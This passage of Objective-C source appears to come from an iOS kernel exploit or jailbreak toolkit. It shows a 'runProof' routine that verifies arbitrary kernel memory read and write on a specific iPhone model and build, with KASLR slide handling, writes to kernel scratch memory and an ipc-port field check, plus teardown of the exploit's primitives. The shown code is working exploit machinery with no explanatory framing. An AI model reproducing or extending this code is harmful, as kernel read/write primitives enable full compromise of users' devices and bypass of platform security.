    if (status == KRWStatusOK) return YES;
    if (error) {
        NSString *message = krw_last_error();
        *error = [NSError errorWithDomain:KRWErrorDomain code:status
            userInfo:@{NSLocalizedDescriptionKey:
                message.length ? message : @"public kwritebuf failed"}];
    }
    return NO;
}

- (BOOL)quiesceTransportWithTimeout:(NSTimeInterval)timeout
                              error:(NSError **)error {
    return [_transport drainPendingUnloadsWithTimeout:timeout error:error];
}

- (BOOL)teardownWithError:(NSError **)error {
    if (_bulkReadSessionActive &&
        ![self endBulkReadSessionWithError:error]) return NO;
    if (_socketCarrierActive &&
        ![self closeStableSocketCarrierWithError:error]) return NO;
    [self emit:@"KRW DEINIT PASS relay_restored=1"];
    return YES;
}

- (BOOL)runProofWithError:(NSError **)error {
    uint64_t proofStart = mach_absolute_time();
    const BOOL writeCapable =
        (self.capabilities & KRWCapabilityArbitraryMappedWrite) != 0;
    if (!self.ready || (writeCapable && !_exactScratchReady)) {
        return [self fail:@"proof requested before KRW initialization"
                         code:77 error:error];
    }

    BOOL dynamicDuoProof = [@(_profile->machine)
            isEqualToString:@"iPhone19,4"] &&
        [@(_profile->build) isEqualToString:@"24A94425"];
    if (dynamicDuoProof) {
        [self emit:[NSString stringWithFormat:
            @"PROOF PLAN allocation=ipc-port mode=libkrw-conformance base=%@ direct=1",
            Hex64(self.runtimeKernelBase)]];
        NSError *conformanceError = nil;
        BOOL conformancePassed = KRWRunLibKRWConformance(
            self.runtimeKernelBase, self.slide,
            ^BOOL(uint64_t address, uint64_t value, NSError **writeError) {
                return [self write64AtAddress:address value:value
                                         error:writeError];
            },
            ^(NSString *line) { [self emit:line]; }, &conformanceError);
        if (!conformancePassed) {
            return [self fail:[NSString stringWithFormat:
                @"dynamic libkrw proof failed: %@",
                conformanceError.localizedDescription ?: @"unknown"]
                             code:83 error:error];
        }
        [self emit:[NSString stringWithFormat:
            @"KWRITE PASS allocation=ipc-port field=ip_qlimit verify=mach-api restore=exact elapsed_ms=%llu",
            ElapsedMilliseconds(proofStart)]];
        [self emit:[NSString stringWithFormat:@"KRW PROOF PASS total_ms=%llu",
            ElapsedMilliseconds(proofStart)]];
        return YES;
    }

    uint64_t textAddress = 0;
    if (__builtin_add_overflow(_profile->textExecBase + 0x400,
                               self.slide, &textAddress)) {
        return [self fail:@"BootKC proof address overflow" code:78 error:error];
    }
    const uint64_t envelopeAddress =
        self.scratchAddress + kKernelDataProofOffset;
    const uint64_t target = envelopeAddress + 3;
    [self emit:[NSString stringWithFormat:
        @"PROOF PLAN read=%@ write_envelope=%@ write_target=%@ write_size=0xd",
        Hex64(textAddress), Hex64(envelopeAddress), Hex64(target)]];
    uint64_t reference = 0;
    uint64_t observedText = 0;
    NSError *readError = nil;
    if (![self bootstrapRead64AtAddress:textAddress value:&reference
                                  error:&readError] ||
        ![self publicReadAtAddress:textAddress output:&observedText
                              size:sizeof(observedText) error:&readError] ||
        observedText != reference) {
        return [self fail:[NSString stringWithFormat:
            @"BootKC kread proof failed: %@",
            readError.localizedDescription ?: @"mismatch"] code:79 error:error];
    }
    [self emit:[NSString stringWithFormat:@"KREAD PASS %@ -> %@ elapsed_ms=%llu",
        Hex64(textAddress), Hex64(observedText),
        ElapsedMilliseconds(proofStart)]];
    if (!writeCapable) {
        [self emit:@"KWRITE SKIP reason=profile-read-only"];
        [self emit:[NSString stringWithFormat:
            @"KRW PROOF PASS mode=read-only total_ms=%llu",
            ElapsedMilliseconds(proofStart)]];
        return YES;
    }

    uint8_t baseline[24] = {0};
    uint8_t expected[24] = {0};
    uint8_t observed[24] = {0};
    uint8_t restored[24] = {0};
    uint8_t marker[13] = {0};
    NSError *writeError = nil;
    if (![self publicReadAtAddress:envelopeAddress output:baseline
                              size:sizeof(baseline) error:&writeError]) {
        return [self fail:[NSString stringWithFormat:
            @"scratch baseline read failed: %@",
            writeError.localizedDescription ?: @"unknown"] code:80 error:error];
    }
    memcpy(expected, baseline, sizeof(expected));
    for (NSUInteger i = 0; i < sizeof(marker); ++i) {
        marker[i] = baseline[3 + i] ^ (uint8_t)(0x41 + i);
    }
    memcpy(expected + 3, marker, sizeof(marker));

    [self emit:[NSString stringWithFormat:
        @"PROOF PHASE write target=%@ envelope=%@ size=0x%zx elapsed_ms=%llu",
        Hex64(target), Hex64(envelopeAddress), sizeof(marker),
        ElapsedMilliseconds(proofStart)]];
    BOOL writeIssued = [self publicWriteAtAddress:target input:marker
                                             size:sizeof(marker)
                                            error:&writeError];
    BOOL writeObserved = writeIssued &&
        [self publicReadAtAddress:envelopeAddress output:observed
                            size:sizeof(observed) error:&writeError] &&
        memcmp(observed, expected, sizeof(expected)) == 0;

    NSError *restoreError = nil;
    [self emit:[NSString stringWithFormat:
        @"PROOF PHASE restore target=%@ size=0x%zx elapsed_ms=%llu",
        Hex64(target), sizeof(marker), ElapsedMilliseconds(proofStart)]];
    BOOL restoreIssued = [self publicWriteAtAddress:target input:baseline + 3
                                               size:sizeof(marker)
                                              error:&restoreError];
    BOOL restoreVerified = restoreIssued &&
        [self publicReadAtAddress:envelopeAddress output:restored
                            size:sizeof(restored) error:&restoreError] &&
        memcmp(restored, baseline, sizeof(baseline)) == 0;
    if (!restoreVerified) {
        return [self fail:[NSString stringWithFormat:
            @"scratch restore failed: %@",
            restoreError.localizedDescription ?: @"mismatch"] code:81 error:error];
    }
    if (!writeObserved) {
        return [self fail:[NSString stringWithFormat:
            @"scratch kwrite proof failed after exact restore: %@",
            writeError.localizedDescription ?: @"mismatch"] code:82 error:error];
    }

    [self emit:[NSString stringWithFormat:
        @"KWRITE PASS %@ size=0x%zx unaligned=1 cross_qword=1 neighbors=preserved restore=exact elapsed_ms=%llu",
        Hex64(target), sizeof(marker), ElapsedMilliseconds(proofStart)]];
    [self emit:[NSString stringWithFormat:@"KRW PROOF PASS total_ms=%llu",
        ElapsedMilliseconds(proofStart)]];
    return YES;
}

@end
